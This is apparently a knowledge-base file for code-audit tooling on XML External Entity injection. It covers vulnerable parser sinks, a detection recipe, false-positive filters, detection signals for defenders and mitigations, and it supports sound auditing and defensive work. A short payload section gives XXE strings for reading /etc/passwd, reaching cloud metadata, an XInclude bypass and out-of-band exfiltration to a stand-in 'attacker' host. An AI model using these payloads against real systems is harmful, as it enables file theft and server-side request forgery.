---
name: sh-kb-xxe
description: "Knowledge base for finding XML External Entity injection - XML parsers configured to resolve external/general entities on untrusted input, enabling file read, SSRF, and DoS. Use when hunting XXE, XInclude, or XSLT injection in XML-consuming endpoints. CWE-611/776/827, OWASP A05:2021-Security Misconfiguration."
---

# XML External Entity (XXE) - Hunter Knowledge Base

An XML parser that resolves external entities processes attacker-supplied XML, letting a DTD declare
entities that read local files, make server-side requests (SSRF), or exhaust resources (billion laughs).

## When to hunt this
Any endpoint that parses XML from users: SOAP, XML APIs, WebDAV (`PROPFIND` bodies), SVG/DOCX/XLSX/PPTX/ODT
uploads (zip-of-XML: `[Content_Types].xml`, `word/document.xml`), SAML responses and metadata, RSS/Atom
import, XML config/plugin upload, `Content-Type: application/xml` or `text/xml` handlers, and server-side
SVG/XSLT/XSD processing. Also **content-type switching**: an endpoint written for JSON that also has an XML
message converter or body parser enabled (Spring converters, ASP.NET XML formatters, legacy Rails/Express
XML parsers) - resend the body as `application/xml`.

## Sinks by ecosystem (grep targets)
- **Java**: `DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `TransformerFactory`,
  `SchemaFactory`/`Validator`, `XPathFactory`, `SAXReader`/`SAXBuilder`/`DocumentHelper.parseText`,
  `Unmarshaller` fed from a `StreamSource`/`InputStream`, `XMLReader` - vulnerable unless external
  entities/DTDs are disabled. OpenSAML/SAML libs, Apache POI/docx4j, Batik (SVG) use these underneath.
- **Python**: `xml.etree.ElementTree` (older), `lxml.etree` with `resolve_entities=True`/custom resolver
  (check lxml version and the explicit flag), `xml.dom.minidom`, `xml.sax`, `lxml.etree.XSLT` - `defusedxml`
  is the safe replacement. `xmltodict` (expat) does not fetch external entities.
- **PHP**: `simplexml_load_string`/`DOMDocument->loadXML`/`XMLReader` with `LIBXML_NOENT`/`LIBXML_DTDLOAD`;
  `XSLTProcessor`.
- **.NET**: `XmlDocument`/`XmlTextReader` with `DtdProcessing=Parse` and a non-null `XmlResolver`;
  `XslCompiledTransform` with `XsltSettings.EnableDocumentFunction`/`EnableScript`; `XPathDocument` on old targets.
- **Node**: `libxmljs` with `noent:true`/`dtdload`, some SOAP configs; `xml2js` and `fast-xml-parser` do not resolve
  external entities by default.
- **Ruby**: `Nokogiri::XML(input) { |c| c.noent }` or `DTDLOAD`/`NOENT` options (defaults are safe); REXML
  entity-expansion DoS.
- **Go**: `encoding/xml` does not resolve external entities (not XXE); check `libxml2` bindings instead.

## Detection recipe
1. `graft grep "DocumentBuilderFactory|SAXParser|XMLInputFactory|SchemaFactory|TransformerFactory|XPathFactory|loadXML|simplexml_load|lxml.etree|etree.fromstring|XmlReader|XmlDocument|DtdProcessing|libxmljs|Nokogiri::XML|noent|resolve_entities" --json`.
2. Confirm the parser reads untrusted XML (HTTP body, upload, SAML, import, queue message) and which
   zip-embedded parts are parsed.
3. Check whether external entities / DTDs are **disabled** (see filters). If defaults are left on (many
   parsers resolve entities by default), flag. For Java, read the factory configuration lines, not just the class name.
4. Check whether the parsed content or parser errors come back to the user (in-band read), or whether only
   out-of-band/error-based exfiltration is possible (lowers confidence, still reportable).
5. Check for user-influenced XSLT or XSD (`xsl:include`, `document()`, `xs:import`) even when DTDs are off.

## Payloads / PoC
- File read: a DOCTYPE with `<!ENTITY xxe SYSTEM "file:///etc/passwd">` then reference `&xxe;` in an element.
- SSRF: `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">`.
- Blind/OOB (parser suppresses output): external DTD hosted by attacker exfiltrating via a parameter entity
  to `http://attacker/?%file;`. When outbound traffic is blocked, error-based exfil by redefining an entity
  from a DTD already present on the server's filesystem ("local DTD" reuse) can surface file content in errors.
- Billion laughs DoS: nested entity expansion.
- SVG/Office upload: embed the DOCTYPE inside the XML part of an uploaded SVG/DOCX.
- **XInclude (no DOCTYPE needed)**: when the app rejects/strips a `DOCTYPE` but drops attacker XML into an
  existing document's body (not the whole document), a `DOCTYPE` declaration isn't possible - instead use
  `xi:include` if the parser has XInclude enabled: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`.
  This bypasses DOCTYPE-based filters entirely, so "no `<!DOCTYPE`" is not itself a false-positive signal -
  check whether XInclude is also disabled (`setXIncludeAware(false)` in Java, or equivalent).

## Variant hunting
- After one unhardened parser, grep the whole repo for every XML entry point: each factory instantiation is
  configured separately, and a shared `XmlUtil` helper is hardened only if all callers use it.
- Sibling formats on the same upload path: SVG, DOCX/XLSX/PPTX, ODT, KML/GPX, RSS, SAML, SOAP, WSDL/XSD, XSLT.
- Libraries that wrap parsers (POI, docx4j, JAXB, SAML toolkits, SOAP stacks, report engines): check the version
  and whether the app calls them with the hardened factory.
- Other transports for the same data: message-queue consumers, file-drop/SFTP importers, batch jobs.
- Content-type negotiation on JSON endpoints, and old API versions that still accept XML.

## False-positive filters
- Parser hardened: `disallow-doctype-decl` true, `external-general-entities`/`external-parameter-entities`
  false, `XMLResolver=null`, `resolve_entities=False`, using `defusedxml`, `LIBXML_NONET` and DTD loading off,
  .NET `DtdProcessing.Prohibit`, Nokogiri default options.
- Java specifically: hardening must **also** set `setXIncludeAware(false)` and `ACCESS_EXTERNAL_DTD`/
  `ACCESS_EXTERNAL_SCHEMA` (and `ACCESS_EXTERNAL_STYLESHEET` for transformers) to `""` (JAXP 1.5+) -
  `disallow-doctype-decl` alone still leaves XInclude and external-schema resolution reachable. For
  SAX/StAX, confirm the hardened factory/property is applied to every reader instance the factory creates,
  not just the factory object itself. StAX needs `IS_SUPPORTING_EXTERNAL_ENTITIES` false and `SUPPORT_DTD` false.
- .NET 4.5.2+ defaults (`XmlReader`, `XDocument`) are safe out of the box; only flag older TFMs or explicit
  `XmlTextReader`/`XmlDocument` use without the settings above. PHP 8.0+ disables external entities by
  default; only flag PHP <8.0 without `libxml_set_external_entity_loader(null)`/`LIBXML_NOENT` off.
- Input is JSON, not XML; or XML comes only from a trusted internal source.
- Evidence for a real finding: untrusted bytes reach a parser whose configuration visibly leaves DTDs or
  entities on (or relies on a default that is on for that library and version), plus a way to observe the
  effect (in-band, OOB, or error). A parser with a custom `EntityResolver` that returns an empty source is hardened.

## CWE / OWASP / severity
CWE-611 (XXE), CWE-776 (entity expansion), CWE-827. OWASP A05:2021. File read of secrets or SSRF to
metadata -> **high/critical**; DoS-only -> medium.

## Chaining hints
XXE file read -> `secrets` (config/keys) -> further access; XXE -> `ssrf` -> cloud metadata/internal;
present in SAML flows -> `auth` bypass; user-supplied XSLT can escalate to file read or code execution
depending on the processor's extension settings.

## Detection signals (for defenders)
- **Web/WAF logs with request bodies** (body, `Content-Type`, status, response size): `<!DOCTYPE`,
  `<!ENTITY`, `SYSTEM`/`PUBLIC` identifiers, `xi:include`, and `file:`/`http:`/`php:` URIs inside XML bodies or
  inside uploaded Office/SVG parts; XML sent to endpoints that normally take JSON.
- **Application logs**: parser errors naming entities or DTDs ("failed to load external entity",
  "DOCTYPE is disallowed", entity referenced but not declared), repeated from one client as probes.
- **Egress/DNS logs** (source workload, destination host, query name): the app server fetching HTTP/FTP or
  resolving an unfamiliar domain right after an XML request, with no user URL feature involved (OOB XXE); or
  connecting to metadata or internal addresses.
- **EDR/file audit** (process, path, operation): the app or parser process reading `/etc/passwd`,
  `/proc/self/environ`, key or config files it does not normally open.
- **Resource telemetry**: CPU/memory spikes and request timeouts on one XML endpoint (entity expansion).
- **Behavior-based ideas**: (1) alert when a request-handling process makes its first outbound connection to a
  new destination within seconds of receiving an XML body; (2) alert on XML-parsing endpoints whose response
  size or latency is far above baseline for one client.
- ATT&CK: T1190 Exploit Public-Facing Application; T1005 Data from Local System; T1552.001 Credentials In
  Files (config or key read); T1499 Endpoint Denial of Service (entity expansion).

## Mitigation
Disable DTDs and external entity resolution on every XML parser handling untrusted input (use the
hardened factory settings above or a safe library like `defusedxml`); also disable XInclude
(`setXIncludeAware(false)`) since it is a separate feature from DTD/entity processing and is not covered by
`disallow-doctype-decl`; never accept user-supplied XSLT/XSD, or run it with extension functions and external
access disabled; disable unused XML content types on JSON endpoints; prefer JSON where possible; validate
uploads that are XML-backed (SVG/Office) with the same hardening.
